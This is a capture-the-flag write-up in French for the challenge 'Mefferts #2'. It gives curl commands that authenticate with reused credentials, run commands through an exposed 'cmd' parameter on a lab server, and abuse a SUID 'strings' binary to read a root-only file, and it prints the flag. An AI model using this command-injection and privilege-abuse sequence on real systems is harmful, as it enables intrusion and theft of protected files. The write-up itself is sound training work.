# Mefferts #2

## Techniques used
Ce challenge est la suite directe de **Mefferts**, l'objectif étant cette fois de récupérer le flag `root.txt`.

Je me suis reconnecté au site en réutilisant les identifiants obtenus dans la première partie : `uweThePuzzleMaster` et `i_W4N7_70_C0Ll3C7_4Ll_Pu22l35`.

L'envoi de ces identifiants sur `/recovery.php` m'a renvoyé le cookie de session `login=uwe:thisisnotevennecessary` et m'a redirigé vers la page secrète `/my_very_secret_dir/index.php`. Cette page exposait toujours le paramètre `cmd` permettant d'exécuter des commandes système.

Après avoir validé l'accès avec la commande `id`, j'ai réutilisé le binaire avec le bit SUID repéré précédemment (`/usr/bin/x86_64-linux-gnu-strings`). Comme ce binaire tourne avec les privilèges de root, je l'ai exécuté sur `/root/root.txt` pour afficher directement le flag :
```text
EPI{whA7_i5_7Hi5_5h3Ng5h0u_3Xaminx_i5_11x11_w7f}
```

-----

## Tools used
J'ai utilisé curl pour automatiser l'authentification HTTP, récupérer le cookie de session et exploiter le paramètre d'exécution de commandes (RCE).

-----

## Commands typed and their output

### Commande 1 : Authentification et récupération du cookie
```bash
curl -i -X POST http://10.10.0.10:22/recovery.php -d "user=uweThePuzzleMaster&pass=i_W4N7_70_C0Ll3C7_4Ll_Pu22l35"
```
Cette commande soumet les identifiants sur l'IP et extrait le cookie de session autorisant l'accès à la page secrète.
```text
HTTP/1.1 302 Found
Set-Cookie: login=uwe%3Athisisnotevennecessary; expires=Sat, 26 Sep 2026 08:20:36 GMT; Max-Age=172800
location: /my_very_secret_dir/index.php
```

### Commande 2 : Vérification de l'exécution de commandes
```bash
curl -s -G -b "login=uwe:thisisnotevennecessary" "http://10.10.0.10:22/my_very_secret_dir/index.php" --data-urlencode "cmd=id"
```
Cette commande confirme que le paramètre cmd permet bien d'exécuter des instructions sur le serveur distant sous l'utilisateur www-data.
```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

### Commande 3 : Lecture du flag root avec le binaire SUID strings
```bash
curl -s -G -b "login=uwe:thisisnotevennecessary" "http://10.10.0.10:22/my_very_secret_dir/index.php" --data-urlencode "cmd=/usr/bin/x86_64-linux-gnu-strings /root/root.txt"
```
Cette commande détourne le binaire strings qui possède les droits root pour lire le fichier root.txt dans le dossier /root/.
```text
EPI{whA7_i5_7Hi5_5h3Ng5h0u_3Xaminx_i5_11x11_w7f}
```